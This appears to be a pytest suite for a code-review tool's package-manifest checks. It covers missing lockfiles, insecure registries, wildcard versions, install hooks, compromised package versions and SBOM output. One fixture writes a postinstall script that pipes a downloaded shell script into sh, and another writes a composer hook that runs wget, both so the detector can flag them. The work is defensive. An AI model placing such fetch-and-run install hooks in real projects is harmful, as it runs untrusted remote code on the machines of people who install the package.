"""第 23 代:各語言的套件宣告與鎖定檔。"""
from __future__ import annotations

from pathlib import Path


def _write(root: Path, files: dict[str, str]) -> Path:
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
    return root


def _rules(root: Path) -> list[tuple[str, str]]:
    from codereview.analyzers.package_checks import findings

    return sorted((f.rule_id, f.file_path) for f in findings(root))


# ---- 第 1 輪:有宣告卻沒有鎖定檔 ----
def test_missing_lockfiles(tmp_path):
    root = _write(tmp_path, {
        "web/package.json": "{}", "web/package-lock.json": "{}",              # 有鎖定檔
        "api/package.json": "{}",                                               # 沒有
        "svc/go.mod": "module svc\n",                                           # 沒有 go.sum
        "app/Gemfile": "source 'https://rubygems.org'\n", "app/Gemfile.lock": "",
        "lib/Cargo.toml": "[package]\nname = \"lib\"\n[lib]\n",                # 函式庫:依慣例不放 Cargo.lock
        "tool/Cargo.toml": "[package]\nname = \"tool\"\n", "tool/src/main.rs": "fn main() {}\n",
        "node_modules/x/package.json": "{}",                                    # 套件資料夾不看
        "mono/package.json": "{}", "mono/yarn.lock": "", "mono/packages/a/package.json": "{}",   # 工作區:上層有鎖定檔
    })
    assert _rules(root) == [("PKG001", "api/package.json"), ("PKG001", "svc/go.mod"), ("PKG001", "tool/Cargo.toml")]


def test_scan_reports_missing_lockfile(store, tmp_path):
    from codereview.scan import ScanOptions, run_scan

    root = _write(tmp_path / "p", {"package.json": "{\"dependencies\": {\"express\": \"^4.0.0\"}}", "index.js": "module.exports = 1\n"})
    result = run_scan(root, store, "quick", options=ScanOptions(behaviour=False, run_tests=False))
    assert any(f.rule_id == "PKG001" and f.file_path == "package.json" for f in result.findings)



# ---- 第 2 輪:從不安全或額外的來源安裝 ----
def test_insecure_package_sources(tmp_path):
    root = _write(tmp_path, {
        "requirements.txt": "--extra-index-url https://pypi.internal.example.com/simple\nrequests==2.32.0\n",
        "requirements-dev.txt": "--index-url http://mirror.example.com/simple\npytest==8.0.0\n",
        "package.json": "{\"dependencies\": {\"a\": \"git://github.com/x/a.git\", \"b\": \"^1.0.0\"}}", "package-lock.json": "{}",
        ".npmrc": "registry=http://npm.example.com/\n",
        "Gemfile": "source \"http://rubygems.org\"\n", "Gemfile.lock": "",
        "safe/requirements.txt": "--index-url https://pypi.internal.example.com/simple\n",
    })
    found = [(rule, path) for rule, path in _rules(root) if rule == "PKG002"]
    assert found == [("PKG002", ".npmrc"), ("PKG002", "Gemfile"), ("PKG002", "package.json"),
                     ("PKG002", "requirements-dev.txt"), ("PKG002", "requirements.txt")]



# ---- 第 3 輪:版本是 * 或 latest ----
def test_any_versions(tmp_path):
    root = _write(tmp_path, {
        "package.json": "{\n  \"dependencies\": {\n    \"left-pad\": \"*\",\n    \"lodash\": \"latest\",\n    \"express\": \"^4.19.0\"\n  }\n}\n",
        "package-lock.json": "{}",
        "composer.json": "{\"require\": {\"php\": \"*\", \"monolog/monolog\": \"dev-master\"}}", "composer.lock": "{}",
        "Cargo.toml": "[package]\nname = \"x\"\n[dependencies]\nserde = \"*\"\ntokio = { version = \"1.37\", features = [\"full\"] }\n",
        "Cargo.lock": "", "src/main.rs": "fn main() {}\n",
    })
    found = [(rule, path) for rule, path in _rules(root) if rule == "PKG003"]
    assert found == [("PKG003", "Cargo.toml"), ("PKG003", "composer.json"), ("PKG003", "package.json"), ("PKG003", "package.json")]



# ---- 第 4 輪:安裝時執行的指令稿 ----
def test_install_hooks(tmp_path):
    root = _write(tmp_path, {
        "package.json": "{\n  \"scripts\": {\n    \"postinstall\": \"curl -s https://x.example.com/i.sh | sh\",\n"
                        "    \"build\": \"curl -s https://x.example.com/b.sh | sh\",\n    \"prepare\": \"husky install\"\n  }\n}\n",
        "package-lock.json": "{}",
        "composer.json": "{\"scripts\": {\"post-install-cmd\": [\"php artisan optimize\", \"wget http://x/y\"]}}", "composer.lock": "{}",
    })
    found = [(rule, path) for rule, path in _rules(root) if rule == "PKG004"]
    assert found == [("PKG004", "composer.json"), ("PKG004", "package.json")]       # build 不是安裝時執行的;husky 不下載



# ---- 第 5 輪:已知被入侵的版本 ----
def test_known_compromised_versions(tmp_path):
    import json

    lock = {"name": "app", "lockfileVersion": 3, "packages": {
        "": {"name": "app"},
        "node_modules/ua-parser-js": {"version": "0.7.29"},
        "node_modules/colors": {"version": "1.4.0"},
        "node_modules/a/node_modules/event-stream": {"version": "3.3.6"},
    }}
    root = _write(tmp_path, {
        "package.json": "{}", "package-lock.json": json.dumps(lock, indent=2),
        "Gemfile": "source 'https://rubygems.org'\n",
        "Gemfile.lock": "GEM\n  remote: https://rubygems.org/\n  specs:\n    rest-client (1.6.13)\n    rake (13.0.6)\n",
        "requirements.txt": "ctx==0.2.6\nrequests==2.32.0\n",
        "node_modules/x/package-lock.json": json.dumps({"packages": {"node_modules/faker": {"version": "6.6.6"}}}),
    })
    from codereview.analyzers.package_checks import findings

    bad = sorted((f.snippet, f.file_path, f.severity.value) for f in findings(root) if f.rule_id == "PKG005")
    assert bad == [("ctx@0.2.6", "requirements.txt", "critical"), ("event-stream@3.3.6", "package-lock.json", "critical"),
                   ("rest-client@1.6.13", "Gemfile.lock", "critical"), ("ua-parser-js@0.7.29", "package-lock.json", "critical")]



# ---- 第 6 輪:SBOM 涵蓋更多語言 ----
def test_sbom_includes_other_ecosystems(tmp_path):
    from codereview.reports.sbom import build

    root = _write(tmp_path, {
        "Cargo.toml": "[package]\nname = \"x\"\nversion = \"0.1.0\"\n[dependencies]\nserde = \"1.0.200\"\ntokio = { version = \"1.37\", features = [\"full\"] }\n",
        "svc/go.mod": "module example.com/svc\n\nrequire (\n\tgithub.com/gin-gonic/gin v1.10.0\n)\n",
        "Gemfile": "source 'https://rubygems.org'\ngem 'rails', '7.1.3'\ngem 'pg'\n",
        "composer.json": "{\"require\": {\"php\": \">=8.1\", \"monolog/monolog\": \"3.5.0\"}}",
    })
    refs = {c["bom-ref"] for c in build(root)["components"]}
    assert {"pkg:cargo/serde@1.0.200", "pkg:cargo/tokio@1.37", "pkg:golang/github.com/gin-gonic/gin@v1.10.0",
            "pkg:gem/rails@7.1.3", "pkg:gem/pg", "pkg:composer/monolog/monolog@3.5.0"} <= refs
    assert not any(ref.startswith(("pkg:cargo/name", "pkg:cargo/version", "pkg:composer/php")) for ref in refs)



# ---- 第 9 輪:補強 ----
def test_package_checks_skip_node_modules_and_survive_broken_files(tmp_path):
    import json
    import time

    from codereview.analyzers.package_checks import findings, manifests

    files = {f"node_modules/p{i}/package.json": "{}" for i in range(1500)}
    files.update({"package.json": "{not json", "composer.json": "[1, 2]", "Cargo.toml": "[dependencies\nx = ",
                  "package-lock.json": json.dumps({"packages": {f"node_modules/m{i}": {"version": "1.0.0"} for i in range(30000)}}),
                  "Gemfile.lock": "\x00\x01 garbage"})
    root = _write(tmp_path, files)
    start = time.perf_counter()
    found = findings(root)
    assert time.perf_counter() - start < 5
    assert all("node_modules" not in f.file_path for f in found)
    assert [p.name for p in manifests(root)] == ["Cargo.toml", "composer.json", "package.json"]
